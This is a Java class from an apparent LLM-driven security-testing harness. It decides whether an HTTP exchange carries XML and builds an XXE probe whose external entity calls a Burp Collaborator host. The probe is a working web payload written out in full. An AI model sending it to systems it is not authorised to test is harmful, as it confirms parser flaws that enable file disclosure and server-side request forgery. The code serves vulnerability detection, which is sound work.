package com.harness.llm.logic;

import java.util.regex.Pattern;

/**
 * xxe_validation's target check and payload. ValidationExecutor sends the
 * payload with a Burp Collaborator host (active mode only) and posts the
 * payload id and the interactions Collaborator returned; the harness judges.
 */
public final class XxeCollaboratorLogic {

    private static final Pattern XML_DECLARATION = Pattern.compile("^\\s*<\\?xml\\b", Pattern.CASE_INSENSITIVE);
    private static final Pattern XML_ROOT_ELEMENT = Pattern.compile("^\\s*<[a-zA-Z_][\\w:-]*[\\s>]");

    private XxeCollaboratorLogic() {}

    /**
     * True if this exchange is worth an XXE test at all: either the
     * Content-Type says so, or the body itself is well-formed-looking
     * XML. Checking the body too (not just Content-Type) matters
     * because some real APIs accept XML with an incorrect or generic
     * Content-Type header.
     */
    public static boolean isXmlLike(String contentType, String body) {
        if (contentType != null && contentType.toLowerCase().contains("xml")) return true;
        if (body == null || body.isBlank()) return false;
        String trimmed = body.stripLeading();
        return XML_DECLARATION.matcher(trimmed).find() || XML_ROOT_ELEMENT.matcher(trimmed).find();
    }

    /**
     * Builds a minimal, schema-agnostic external-entity test document
     * rather than trying to graft an entity reference into the
     * original body's (unknown) schema. This deliberately replaces the
     * original body entirely: external entity resolution happens
     * during low-level XML parsing, generally before any
     * application-level schema validation, so a Collaborator
     * interaction is expected to fire even if the application then
     * rejects the document afterward for looking nothing like what it
     * expected. If the parser never reaches entity resolution at all
     * (e.g. it validates against a schema before parsing, which is
     * unusual but possible), this specific payload shape would produce
     * a false negative -- inconclusive, not a proof of safety.
     */
    public static String buildPayload(String collaboratorHost) {
        return "<?xml version=\"1.0\"?>\n"
                + "<!DOCTYPE harness [<!ENTITY xxe SYSTEM \"http://" + collaboratorHost + "/xxe\">]>\n"
                + "<harness>&xxe;</harness>";
    }
}
